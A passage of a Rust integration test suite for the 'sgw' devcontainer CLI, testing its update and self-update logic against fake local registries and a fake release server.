fn asking_for_help_or_turning_it_off_leaves_the_store_alone() {
    let f = fixture();
    let out = sgw(&f, &["var", "--help"])
        .env("FAKE_STORE", "locked")
        .output()
        .unwrap();
    assert!(out.status.success());
    assert!(!log(&f).contains("store-status"), "{}", log(&f));
    let f = fixture();
    let out = sgw(&f, &["restart"])
        .env("FAKE_STORE", "locked")
        .env("SGW_NO_AUTO_UNLOCK", "1")
        .env("SGW_PASSPHRASE_DIR", stored_passphrase(&f))
        .output()
        .unwrap();
    assert!(out.status.success());
    assert!(!log(&f).contains(" sekimore-relay unlock"), "{}", log(&f));
}

// ---- #378: language images in a project's Dockerfile ----

/// A registry that answers the token request and each image's tag list, and nothing else.
fn fake_registry(tags: &'static [(&'static str, &'static [&'static str])]) -> String {
    use std::io::{BufRead, BufReader, Write};
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = listener.local_addr().unwrap();
    std::thread::spawn(move || {
        for stream in listener.incoming().flatten() {
            let mut reader = BufReader::new(stream.try_clone().unwrap());
            let mut first = String::new();
            reader.read_line(&mut first).unwrap_or(0);
            let mut line = String::new();
            while reader.read_line(&mut line).unwrap_or(0) > 2 {
                line.clear();
            }
            let path = first.split_whitespace().nth(1).unwrap_or("");
            let body = if path.starts_with("/token") {
                r#"{"token":"t"}"#.to_string()
            } else {
                let found = tags
                    .iter()
                    .find(|(name, _)| path.starts_with(&format!("/v2/{name}/tags/list")));
                let list: Vec<String> = found
                    .map(|(_, t)| t.iter().map(|s| format!("\"{s}\"")).collect())
                    .unwrap_or_default();
                format!(r#"{{"tags":[{}]}}"#, list.join(","))
            };
            let mut s = stream;
            let _ = write!(
                s,
                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                body.len()
            );
        }
    });
    format!("http://{addr}")
}

#[test]
fn update_raises_a_tracked_language_image_and_leaves_a_legacy_one() {
    let version: &'static str = env!("CARGO_PKG_VERSION");
    let gw_tags: &'static [&'static str] = Box::leak(Box::new([version]));
    let registry = fake_registry(Box::leak(Box::new([
        ("amakata/sekimore-gw", gw_tags),
        (
            "amakata/sgw-lang-php",
            &[
                "8.3.26-1-bookworm",
                "8.3.33-1-bookworm",
                "8.3.35-1-bookworm",
                "8.4.2-1-bookworm",
            ][..],
        ),
        ("amakata/sgw-lang-python", &["2.7.18-1-bookworm"][..]),
    ])));
    let f = fixture();
    let dir = f._tmp.path().join("langs");
    assert!(sgw(&f, &["init", dir.to_str().unwrap()])
        .output()
        .unwrap()
        .status
        .success());
    // #741: the language images are the project's, in its Dockerfile.local
    let dockerfile = dir.join(".devcontainer/Dockerfile.local");
    let text = std::fs::read_to_string(dir.join(".devcontainer/Dockerfile"))
        .unwrap()
        .replace(
            &format!("FROM ghcr.io/amakata/sgw-devcontainer-base:{version}\n"),
            "ARG SGW_BASE\nFROM ${SGW_BASE}\n",
        );
    std::fs::write(
        &dockerfile,
        format!(
            "FROM ghcr.io/amakata/sgw-lang-php:8.3.26-1-bookworm AS php\nFROM ghcr.io/amakata/sgw-lang-python:2.7.18-1-bookworm AS py27\n{text}"
        ),
    )
    .unwrap();
    std::fs::write(
        dir.join(".devcontainer/compose.local.yml"),
        "services:\n  dev:\n    build:\n      dockerfile: Dockerfile.local\n",
    )
    .unwrap();
    let before = std::fs::read_to_string(&dockerfile).unwrap();

    let out = sgw(&f, &["update"])
        .env("SGW_REGISTRY_URL", &registry)
        .current_dir(&dir)
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        out.status.success(),
        "{stdout}{}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(
        stdout.contains("8.3.26-1-bookworm") && stdout.contains("8.3.35-1-bookworm"),
        "{stdout}"
    );

    let out = sgw(&f, &["update", "--apply", "--yes"])
        .env("SGW_REGISTRY_URL", &registry)
        .current_dir(&dir)
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    // the project's file is never written: the newer tag is said, within its line only
    assert_eq!(std::fs::read_to_string(&dockerfile).unwrap(), before);
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        stdout.contains(".devcontainer/Dockerfile.local: ghcr.io/amakata/sgw-lang-php:8.3.26-1-bookworm has a newer tag on its line, 8.3.35-1-bookworm"),
        "{stdout}"
    );
    assert!(!stdout.contains("8.4.2"), "never across a line: {stdout}");
    assert!(
        !stdout.contains("sgw-lang-python:2.7.18-1-bookworm has"),
        "{stdout}"
    );
}

/// #390: with a release newer than this sgw, the report names it as the newest and says that
/// `--apply` moves sgw first — not this sgw's own version as though nothing were to do.
#[test]
fn update_reports_a_newer_release_than_this_sgw_as_the_newest() {
    // #619: a newer release of this sgw's line; one of another line is only offered
    let newer = releases().patch;
    let registry = fake_registry(leak_tags(vec!["0.2.40".into(), newer.clone()]));
    let f = fixture();
    let dir = f._tmp.path().join("newer");
    assert!(sgw(&f, &["init", dir.to_str().unwrap()])
        .output()
        .unwrap()
        .status
        .success());
    let out = sgw(&f, &["update"])
        .env("SGW_REGISTRY_URL", &registry)
        .current_dir(&dir)
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(out.status.success(), "{stdout}");
    let gateway = stdout
        .lines()
        .find(|l| l.starts_with("gateway"))
        .unwrap_or_default()
        .to_string();
    assert!(
        gateway.contains(&newer) && gateway.contains("sgw update --apply"),
        "{stdout}"
    );
    assert!(!stdout.contains("Everything is up to date."), "{stdout}");
}

// ---- #619: sgw update stays on the project's own line ----

/// This sgw's version as (X, Y, Z) and its prerelease, if any: the tests name the releases
/// around it.
fn own_version() -> (u64, u64, u64, Option<String>) {
    let (core, pre) = match env!("CARGO_PKG_VERSION").split_once('-') {
        Some((c, p)) => (c, Some(p.to_string())),
        None => (env!("CARGO_PKG_VERSION"), None),
    };
    let v: Vec<u64> = core.split('.').map(|p| p.parse().unwrap()).collect();
    (v[0], v[1], v[2], pre)
}

/// The releases a test publishes: the next of this sgw's line (`0.2.87` beside a 0.2.86 sgw,
/// `0.3.0-alpha.12` beside a 0.3.0-alpha.11 one, whose projects are on a prerelease), and the
/// first two of the line after it (`0.3.0`, `0.3.1`).
struct Releases {
    patch: String,
    next_0: String,
    next_1: String,
    next_line: String,
    own_line: String,
    /// a prerelease of the line after that, which the notice never names
    after_next_alpha: String,
    /// the newest release of the line before this sgw's
    prev: String,
}

fn releases() -> Releases {
    let (a, b, c, pre) = own_version();
    let patch = match pre {
        // `alpha.11` → `alpha.12`
        Some(p) => {
            let (word, n) = p.rsplit_once('.').unwrap();
            format!("{a}.{b}.{c}-{word}.{}", n.parse::<u64>().unwrap() + 1)
        }
        None => format!("{a}.{b}.{}", c + 1),
    };
    Releases {
        patch,
        prev: format!("{a}.{}.9", b - 1),
        next_0: format!("{a}.{}.0", b + 1),
        next_1: format!("{a}.{}.1", b + 1),
        next_line: format!("{a}.{}", b + 1),
        own_line: format!("{a}.{b}"),
        after_next_alpha: format!("{a}.{}.0-alpha.1", b + 2),
    }
}

fn leak_tags(tags: Vec<String>) -> &'static [(&'static str, &'static [&'static str])] {
    let tags: Vec<&'static str> = tags
        .into_iter()
        .map(|t| &*Box::leak(t.into_boxed_str()))
        .collect();
    let tags: &'static [&'static str] = Box::leak(tags.into_boxed_slice());
    Box::leak(Box::new([("amakata/sekimore-gw", tags)]))
}

/// A registry that refuses everything, the way a rate limit does.
fn refusing_registry() -> String {
    use std::io::{BufRead, BufReader, Write};
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = listener.local_addr().unwrap();
    std::thread::spawn(move || {
        for stream in listener.incoming().flatten() {
            let mut reader = BufReader::new(stream.try_clone().unwrap());
            let mut line = String::new();
            while reader.read_line(&mut line).unwrap_or(0) > 2 {
                line.clear();
            }
            let mut s = stream;
            let _ = write!(
                s,
                "HTTP/1.1 429 Too Many Requests\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
            );
        }
    });
    format!("http://{addr}")
}

/// A project this sgw wrote, its pins (gateway, base, sgw.toml) moved to `version`; sgw.toml in
/// the shape from before #740 unless `version` is this sgw's.
fn project_at(f: &Fixture, name: &str, version: &str) -> PathBuf {
    let dir = f._tmp.path().join(name);
    assert!(sgw(f, &["init", dir.to_str().unwrap()])
        .output()
        .unwrap()
        .status
        .success());
    let own = env!("CARGO_PKG_VERSION");
    for (file, from, to) in [
        (
            ".devcontainer/docker-compose.yml",
            format!("sekimore-gw:{own}"),
            format!("sekimore-gw:{version}"),
        ),
        (
            ".devcontainer/Dockerfile",
            format!("sgw-devcontainer-base:{own}"),
            format!("sgw-devcontainer-base:{version}"),
        ),
        // #741: SGW_BASE
        (
            ".devcontainer/docker-compose.yml",
            format!("sgw-devcontainer-base:{own}"),
            format!("sgw-devcontainer-base:{version}"),
        ),
    ] {
        let path = dir.join(file);
        let text = std::fs::read_to_string(&path).unwrap();
        assert!(text.contains(&from), "{file}: {text}");
        std::fs::write(&path, text.replace(&from, &to)).unwrap();
    }
    // another sgw's project: as an sgw from before #740 wrote it
    if version != own {
        legacy_toml(&dir, version);
    }
    dir
}

/// A copy of sgw that a self-update may replace, and the release server it would take the new
/// one from: the new one is a script that logs how it was run again.
struct SelfUpdating {
    copy: PathBuf,
    releases: String,
    seen: std::sync::Arc<std::sync::Mutex<Vec<String>>>,
    ran: PathBuf,
}

fn self_updating(f: &Fixture, name: &str) -> SelfUpdating {
    use sha2::Digest;
    let copy = f._tmp.path().join(format!("{name}-bin/sgw"));
    std::fs::create_dir_all(copy.parent().unwrap()).unwrap();
    std::fs::copy(env!("CARGO_BIN_EXE_sgw"), &copy).unwrap();
    let ran = f._tmp.path().join(format!("{name}-ran.log"));
    let script = format!(
        "#!/bin/sh\ncase \"$1\" in --version) echo 'sgw 9.9.9 (fake)'; exit 0 ;; esac\necho \"ran: $* to=${{SGW_UPDATE_TO:-}} again=${{SGW_SELF_UPDATED:-}}\" >> '{}'\n",
        ran.display()
    );
    let archive = release_archive(script.as_bytes());
    let sum = hex::encode(sha2::Sha256::digest(&archive));
    let (releases, seen) = release_server(archive, format!("{sum}  sgw-x.tar.gz\n"));
    SelfUpdating {
        copy,
        releases,
        seen,
        ran,
    }
}

impl SelfUpdating {
    fn run(&self, f: &Fixture, dir: &Path, registry: &str, args: &[&str]) -> std::process::Output {
        // a copy just written can still be open for writing in a child another test forked
        // meanwhile ("Text file busy"): try again, briefly
        for _ in 0..50 {
            let out = sgw_as(&self.copy, f, args)
                .env_remove("SGW_SELF_UPDATED")
                .env_remove("SGW_UPDATE_TO")
                .env("SGW_REGISTRY_URL", registry)
                .env("SGW_RELEASES_URL", &self.releases)
                .current_dir(dir)
                .output();
            match out {
                Err(e) if e.kind() == std::io::ErrorKind::ExecutableFileBusy => {
                    std::thread::sleep(std::time::Duration::from_millis(100))
                }
                other => return other.unwrap(),
            }
        }
        panic!("{} stayed busy", self.copy.display())
    }

    /// The version a self-update fetched, if one did.
    fn fetched(&self) -> Option<String> {
        self.seen.lock().unwrap().iter().find_map(|p| {
            let rest = p.split("/download/v").nth(1)?;
            Some(rest.split('/').next()?.to_string())
        })
    }

    fn ran(&self) -> String {
        std::fs::read_to_string(&self.ran).unwrap_or_default()
    }
}

fn text(out: &std::process::Output) -> (String, String) {
    (
        String::from_utf8_lossy(&out.stdout).into_owned(),
        String::from_utf8_lossy(&out.stderr).into_owned(),
    )
}

/// A project on this sgw's line, with the line's next patch and a newer line published: it
/// stays on its line, takes the patch (sgw first), and is told about the newer line in one line.
#[test]
fn update_stays_on_the_project_s_line_and_offers_the_newer_one() {
    let r = releases();
    let registry = fake_registry(leak_tags(vec![
        env!("CARGO_PKG_VERSION").to_string(),
        r.patch.clone(),
        r.next_0.clone(),
        r.next_1.clone(),
        r.after_next_alpha.clone(),
        r.own_line.clone(),
        "latest".into(),
    ]));
    let f = fixture();
    let dir = project_at(&f, "line", env!("CARGO_PKG_VERSION"));
    let out = sgw(&f, &["update"])
        .env("SGW_REGISTRY_URL", &registry)
        .current_dir(&dir)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    let gateway = stdout.lines().find(|l| l.starts_with("gateway")).unwrap();
    assert!(gateway.contains(&r.patch), "{stdout}");
    assert!(!gateway.contains(&r.next_1), "{stdout}");
    let notice: Vec<&str> = stdout
        .lines()
        .filter(|l| l.starts_with("A newer line is out"))
        .collect();
    assert_eq!(notice.len(), 1, "{stdout}");
    assert!(
        notice[0].contains(&format!("{} (newest {})", r.next_line, r.next_1))
            && notice[0].contains(&format!("sgw update --to {}", r.next_line))
            && notice[0].contains(&format!("blob/v{}/UPGRADING.md", r.next_1)),
        "{stdout}"
    );

    // --apply: sgw moves to the line's patch, and is run again with nothing more
    let su = self_updating(&f, "line");
    let out = su.run(&f, &dir, &registry, &["update", "--apply", "--yes"]);
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    assert_eq!(su.fetched().as_deref(), Some(r.patch.as_str()), "{stdout}");
    assert_eq!(su.ran(), "ran: update --apply --yes to= again=1\n");
}

/// `--to X.Y` moves to that line's newest, `--to X.Y.Z` to that version; the sgw that does it
/// is installed first and gets `--to` through the environment.
#[test]
fn update_to_a_line_or_a_version_moves_there() {
    let r = releases();
    let registry = fake_registry(leak_tags(vec![
        env!("CARGO_PKG_VERSION").to_string(),
        r.patch.clone(),
        r.next_0.clone(),
        r.next_1.clone(),
    ]));
    let f = fixture();
    let dir = project_at(&f, "to", env!("CARGO_PKG_VERSION"));
    let before = std::fs::read_to_string(dir.join(".devcontainer/docker-compose.yml")).unwrap();

    let out = sgw(&f, &["update", "--to", &r.next_line])
        .env("SGW_REGISTRY_URL", &registry)
        .current_dir(&dir)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    let gateway = stdout.lines().find(|l| l.starts_with("gateway")).unwrap();
    assert!(gateway.contains(&r.next_1), "{stdout}");
    assert!(
        stdout.contains(&format!("Next: sgw update --apply --to {}", r.next_line)),
        "{stdout}"
    );
    assert!(!stdout.contains("A newer line is out"), "{stdout}");

    let su = self_updating(&f, "to-line");
    let out = su.run(
        &f,
        &dir,
        &registry,
        &["update", "--apply", "--to", &r.next_line, "--yes"],
    );
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    assert_eq!(su.fetched().as_deref(), Some(r.next_1.as_str()));
    assert_eq!(
        su.ran(),
        format!("ran: update --apply --yes to={} again=1\n", r.next_line)
    );

    let su = self_updating(&f, "to-version");
    let out = su.run(
        &f,
        &dir,
        &registry,
        &["update", "--apply", &format!("--to={}", r.next_0)],
    );
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    assert_eq!(su.fetched().as_deref(), Some(r.next_0.as_str()));
    assert_eq!(
        su.ran(),
        format!("ran: update --apply to={} again=1\n", r.next_0)
    );
    // this sgw wrote nothing: the sgw it installed does
    assert_eq!(
        std::fs::read_to_string(dir.join(".devcontainer/docker-compose.yml")).unwrap(),
        before
    );
}

/// #630: a project on a newer line than this sgw: `--to` this sgw's line, or a version of it
/// named in full, is refused before anything is installed, with the way back; without `--to`,
/// sgw moves up to the project's line. A project on a prerelease of that line is read too.
#[test]
fn update_never_moves_down_a_line() {
    let r = releases();
    let registry = fake_registry(leak_tags(vec![
        env!("CARGO_PKG_VERSION").to_string(),
        r.patch.clone(),
        format!("{}-beta.1", r.next_0),
        r.next_0.clone(),
        r.next_1.clone(),
    ]));
    let f = fixture();
    let dir = project_at(&f, "down", &r.next_1);
    let compose = std::fs::read_to_string(dir.join(".devcontainer/docker-compose.yml")).unwrap();

    let out = sgw(&f, &["update", "--to", &r.own_line])
        .env("SGW_REGISTRY_URL", &registry)
        .current_dir(&dir)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains(&format!(
            "--to {}: the project is on {}, and sgw update does not move a project down a line.",
            r.own_line, r.next_line
        )) && stderr.contains(&format!("sgw self-update --version {}", r.patch))
            && stderr.contains("git switch")
            && stderr.contains("sgw recreate")
            && stderr.contains(&format!("blob/v{}/UPGRADING.md", r.next_1)),
        "{stderr}"
    );
    assert!(stderr.contains("Nothing was changed."), "{stderr}");
    assert!(
        !stdout.contains("Next:"),
        "the preview offers no command: {stdout}"
    );

    // named in full, from a release or from a prerelease of the newer line: refused, and this sgw
    // is not replaced
    let pre = project_at(&f, "down-pre", &format!("{}-beta.1", r.next_0));
    for (name, dir) in [("down-named", &dir), ("down-from-pre", &pre)] {
        let su = self_updating(&f, name);
        let out = su.run(
            &f,
            dir,
            &registry,
            &["update", "--apply", "--yes", "--to", &r.patch],
        );
        let (stdout, stderr) = text(&out);
        assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
        assert!(
            stderr.contains("does not move a project down a line")
                && stderr.contains(&format!("sgw self-update --version {}", r.patch)),
            "{stderr}"
        );
        assert_eq!(su.fetched(), None, "{name}: nothing installed");
        assert_eq!(su.ran(), "", "{name}");
    }
    assert_eq!(
        std::fs::read_to_string(dir.join(".devcontainer/docker-compose.yml")).unwrap(),
        compose
    );

    // the sgw on the older line, without --to: the project's line, so sgw moves up to it
    let dir = project_at(&f, "down-up", &r.next_0);
    let out = sgw(&f, &["update"])
        .env("SGW_REGISTRY_URL", &registry)
        .current_dir(&dir)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    let gateway = stdout.lines().find(|l| l.starts_with("gateway")).unwrap();
    assert!(
        gateway.contains(&r.next_1) && gateway.contains("moves sgw first"),
        "{stdout}"
    );
    assert!(
        stdout.contains(&format!("sgw {} is the one for this project", r.next_1)),
        "{stdout}"
    );
    assert!(stdout.contains("Next: sgw update --apply —"), "{stdout}");
}

/// #630: the second run of a command that installed this sgw stops (here: a move down a line,
/// asked of an sgw from before the refusal, which installed this one): it says how to put the
/// previous sgw back, with its version when the first run handed it over.
#[test]
fn a_second_run_that_stops_says_how_to_put_the_previous_sgw_back() {
    let r = releases();
    let registry = fake_registry(leak_tags(vec![
        env!("CARGO_PKG_VERSION").to_string(),
        r.next_1.clone(),
    ]));
    let f = fixture();
    let dir = project_at(&f, "rerun", &r.next_1);
    let own = env!("CARGO_PKG_VERSION");
    for (from, says) in [
        (
            Some(r.next_1.as_str()),
            format!(
                "sgw {own} was installed for this command, in place of sgw {0}, and the command did not finish. To put sgw {0} back: sgw self-update --version {0}",
                r.next_1
            ),
        ),
        (
            None,
            format!("sgw {own} was installed for this command, in place of the sgw you ran"),
        ),
    ] {
        let mut cmd = sgw(&f, &["update", "--apply", "--yes"]);
        cmd.env("SGW_REGISTRY_URL", &registry)
            .env("SGW_SELF_UPDATED", "1")
            .env("SGW_UPDATE_TO", own)
            .current_dir(&dir);
        match from {
            Some(v) => cmd.env("SGW_UPDATED_FROM", v),
            None => cmd.env_remove("SGW_UPDATED_FROM"),
        };
        let out = cmd.output().unwrap();
        let (stdout, stderr) = text(&out);
        assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
        assert!(
            stderr.contains("does not move a project down a line") && stderr.contains(&says),
            "{stderr}"
        );
    }
    // a first run that stops says nothing of the kind
    let out = sgw(&f, &["update", "--to", own])
        .env("SGW_REGISTRY_URL", &registry)
        .env_remove("SGW_SELF_UPDATED")
        .current_dir(&dir)
        .output()
        .unwrap();
    let (_, stderr) = text(&out);
    assert!(
        !stderr.contains("was installed for this command"),
        "{stderr}"
    );
}

/// #631: a move another sgw writes (a newer line, named): the preview and `--notes` say that this
/// sgw cannot show that version's files and UPGRADING sections, and where to read them, instead
/// of an empty list.
#[test]
fn a_move_another_sgw_writes_says_what_cannot_be_shown() {
    let r = releases();
    let registry = fake_registry(leak_tags(vec![
        env!("CARGO_PKG_VERSION").to_string(),
        r.next_0.clone(),
    ]));
    let f = fixture();
    let dir = project_at(&f, "elsewhere", env!("CARGO_PKG_VERSION"));
    let own = env!("CARGO_PKG_VERSION");
    let says = format!(
        "sgw {own} cannot show what {0} does to the template's files, nor its UPGRADING sections",
        r.next_0
    );
    let section = format!(
        "This move goes from {0} to {1}: start with the section \"From {0} to {1}\" there.",
        r.own_line, r.next_line
    );
    let out = sgw(&f, &["update", "--to", &r.next_0])
        .env("SGW_REGISTRY_URL", &registry)
        .current_dir(&dir)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    assert!(
        stdout.contains(&says)
            && stdout.contains(&section)
            && stdout.contains(&format!("blob/v{}/UPGRADING.md", r.next_0)),
        "{stdout}"
    );
    assert!(
        stdout.find(&says) < stdout.find("Next: sgw update --apply --to"),
        "{stdout}"
    );

    let out = sgw(&f, &["update", "--notes", "--to", &r.next_0])
        .env("SGW_REGISTRY_URL", &registry)
        .current_dir(&dir)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    assert!(
        stdout.contains(&says) && stdout.contains(&section),
        "{stdout}"
    );
    assert!(!stdout.contains("no release in between"), "{stdout}");
}

/// #631: the move into this sgw's line from the line before: the apply lists the section of that
/// move when UPGRADING has one, and points at `--notes --since`, which prints what the apply
/// crossed after the pins have moved.
#[test]
fn the_notes_of_a_move_are_there_after_the_apply() {
    let r = releases();
    let own = env!("CARGO_PKG_VERSION");
    let registry = fake_registry(leak_tags(vec![r.prev.clone(), own.to_string()]));
    let f = fixture();
    let dir = project_at(&f, "since", &r.prev);
    let prev_line = r.prev.rsplit_once('.').unwrap().0.to_string();
    let heading = format!("From {prev_line} to {}", r.own_line);
    let has_move_section =
        include_str!("../../UPGRADING.md").contains(&format!("\n## {heading}\n"));
    let out = sgw(&f, &["update", "--apply", "--yes", "--to", own])
        .env("SGW_REGISTRY_URL", &registry)
        .current_dir(&dir)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    assert_eq!(
        stdout.contains(&format!("  {heading}\n")),
        has_move_section,
        "{stdout}"
    );
    assert!(
        stdout.contains(&format!(
            "read the UPGRADING sections listed above: sgw update --notes --since {}",
            r.prev
        )),
        "{stdout}"
    );
    // the pins say this version now: nothing between, and --since names the start
    let out = sgw(&f, &["update", "--notes", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    assert!(String::from_utf8_lossy(&out.stdout).contains("no release in between"));
    let out = sgw(&f, &["update", "--notes", "--offline", "--since", &r.prev])
        .current_dir(&dir)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    assert!(!stdout.contains("no release in between"), "{stdout}");
    assert_eq!(
        stdout.contains(&format!("## {heading}\n")),
        has_move_section,
        "{stdout}"
    );
    // --since is a version, and goes with --notes only
    let out = sgw(&f, &["update", "--notes", "--offline", "--since", "0.2"])
        .current_dir(&dir)
        .output()
        .unwrap();
    assert_eq!(out.status.code(), Some(1));
    assert!(String::from_utf8_lossy(&out.stderr).contains("--since 0.2: not a version"));
    let out = sgw(&f, &["update", "--offline", "--since", &r.prev])
        .current_dir(&dir)
        .output()
        .unwrap();
    assert_eq!(out.status.code(), Some(2));
}

/// #634: a version named below the pins is shown as older, not as an update.
#[test]
fn a_move_to_an_older_version_is_not_shown_as_an_update() {
    let (a, b, c, pre) = own_version();
    // a prerelease of this version is older than it, and is on its line: X.Y.0 has no X.Y.(0-1)
    let older = match (pre, c) {
        (None, 1..) => format!("{a}.{b}.{}", c - 1),
        _ => format!("{a}.{b}.{c}-alpha.0"),
    };
    let registry = fake_registry(leak_tags(vec![
        older.clone(),
        env!("CARGO_PKG_VERSION").to_string(),
    ]));
    let f = fixture();
    let dir = project_at(&f, "older-row", env!("CARGO_PKG_VERSION"));
    let out = sgw(&f, &["update", "--to", &older])
        .env("SGW_REGISTRY_URL", &registry)
        .current_dir(&dir)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    let gateway = stdout.lines().find(|l| l.starts_with("gateway")).unwrap();
    assert!(
        gateway.contains(&older) && gateway.contains("← older") && !gateway.contains("← update"),
        "{stdout}"
    );
}

/// A project on a release is never offered a prerelease: a newer line that has only
/// prereleases is not mentioned, `--to` that line names the prerelease and stops, and `--to` the
/// prerelease in full moves there.
#[test]
fn a_newer_line_of_prereleases_only_is_not_offered() {
    let r = releases();
    let registry = fake_registry(leak_tags(vec![
        env!("CARGO_PKG_VERSION").to_string(),
        format!("{}.0-alpha.11", r.next_line),
    ]));
    let f = fixture();
    let dir = project_at(&f, "pre", env!("CARGO_PKG_VERSION"));
    let out = sgw(&f, &["update"])
        .env("SGW_REGISTRY_URL", &registry)
        .current_dir(&dir)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    assert!(!stdout.contains("A newer line"), "{stdout}");
    assert!(!stdout.contains(&r.next_line), "{stdout}");
    assert!(stdout.contains("Everything is up to date."), "{stdout}");

    // the line alone is refused, naming the prerelease and the command
    let alpha = format!("{}.0-alpha.11", r.next_line);
    let su = self_updating(&f, "pre-line");
    let out = su.run(
        &f,
        &dir,
        &registry,
        &["update", "--apply", "--to", &r.next_line],
    );
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains(&format!(
            "--to {0}: {0} has no release yet; its newest prerelease is {alpha}. To move to it, name it in full: --to {alpha}",
            r.next_line
        )),
        "{stderr}"
    );
    assert_eq!(su.fetched(), None);

    // named in full, it is taken: that sgw first, run again with it
    let su = self_updating(&f, "pre-named");
    let out = su.run(&f, &dir, &registry, &["update", "--apply", "--to", &alpha]);
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    assert_eq!(su.fetched().as_deref(), Some(alpha.as_str()));
    assert_eq!(
        su.ran(),
        format!("ran: update --apply to={alpha} again=1\n")
    );
}

/// The releases cannot be read (a rate limit): said, and never read as "nothing newer" for
/// `--to`; a project on this sgw's line goes on with this sgw, one on another line gets nothing
/// written.
#[test]
fn update_says_when_the_releases_cannot_be_read() {
    let r = releases();
    let registry = refusing_registry();
    let f = fixture();
    let dir = project_at(&f, "unread", env!("CARGO_PKG_VERSION"));
    let out = sgw(&f, &["update"])
        .env("SGW_REGISTRY_URL", &registry)
        .current_dir(&dir)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    assert!(
        stderr.contains("could not ask GHCR for the releases of ghcr.io/amakata/sekimore-gw")
            && stderr.contains("429"),
        "{stderr}"
    );
    assert!(stdout.contains("Everything is up to date."), "{stdout}");

    let out = sgw(&f, &["update", "--to", &r.next_line])
        .env("SGW_REGISTRY_URL", &registry)
        .current_dir(&dir)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains("--to needs the list of releases on GHCR, which could not be read")
            && stderr.contains("429"),
        "{stderr}"
    );

    // a project on another line: this sgw writes nothing there
    let dir = project_at(&f, "unread-other", &r.next_1);
    let compose = std::fs::read_to_string(dir.join(".devcontainer/docker-compose.yml")).unwrap();
    let out = sgw(&f, &["update", "--apply", "--yes"])
        .env("SGW_REGISTRY_URL", &registry)
        .current_dir(&dir)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stdout.contains(&format!(
            "the project is on {}, and its releases could not be read, so nothing is written",
            r.next_line
        )),
        "{stdout}"
    );
    assert_eq!(
        std::fs::read_to_string(dir.join(".devcontainer/docker-compose.yml")).unwrap(),
        compose
    );
}

/// `sgw self-update` without a version takes the newest of its own line, says a newer line is
/// out, and never falls back to `latest`.
#[test]
fn self_update_stays_on_its_line() {
    let r = releases();
    let registry = fake_registry(leak_tags(vec![
        env!("CARGO_PKG_VERSION").to_string(),
        r.patch.clone(),
        r.next_1.clone(),
    ]));
    let f = fixture();
    let su = self_updating(&f, "self");
    let out = su.run(&f, &f.project, &registry, &["self-update"]);
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    assert_eq!(su.fetched().as_deref(), Some(r.patch.as_str()));
    assert!(
        stdout.contains(&format!(
            "A newer line is out: {} (newest {})",
            r.next_line, r.next_1
        )),
        "{stdout}"
    );
    let su = self_updating(&f, "self-unread");
    let out = su.run(&f, &f.project, &refusing_registry(), &["self-update"]);
    let (stdout, stderr) = text(&out);
    assert!(!out.status.success(), "{stdout}{stderr}");
    assert!(
        stderr.contains("could not read the releases on GHCR"),
        "{stderr}"
    );
    assert_eq!(su.fetched(), None, "no fall back to latest");
}

/// An sgw of a newer line than the project (installed by hand for another project): it writes
/// nothing there, does not replace itself with the project's older sgw, and says how to stay or
/// move.
#[test]
fn an_sgw_of_a_newer_line_writes_nothing_in_an_older_project() {
    let r = releases();
    let registry = fake_registry(leak_tags(vec![
        r.prev.clone(),
        env!("CARGO_PKG_VERSION").to_string(),
    ]));
    let f = fixture();
    let dir = project_at(&f, "older", &r.prev);
    let compose = std::fs::read_to_string(dir.join(".devcontainer/docker-compose.yml")).unwrap();
    let prev_line = r.prev.rsplit_once('.').unwrap().0.to_string();
    let su = self_updating(&f, "older");
    let out = su.run(&f, &dir, &registry, &["update", "--apply", "--yes"]);
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
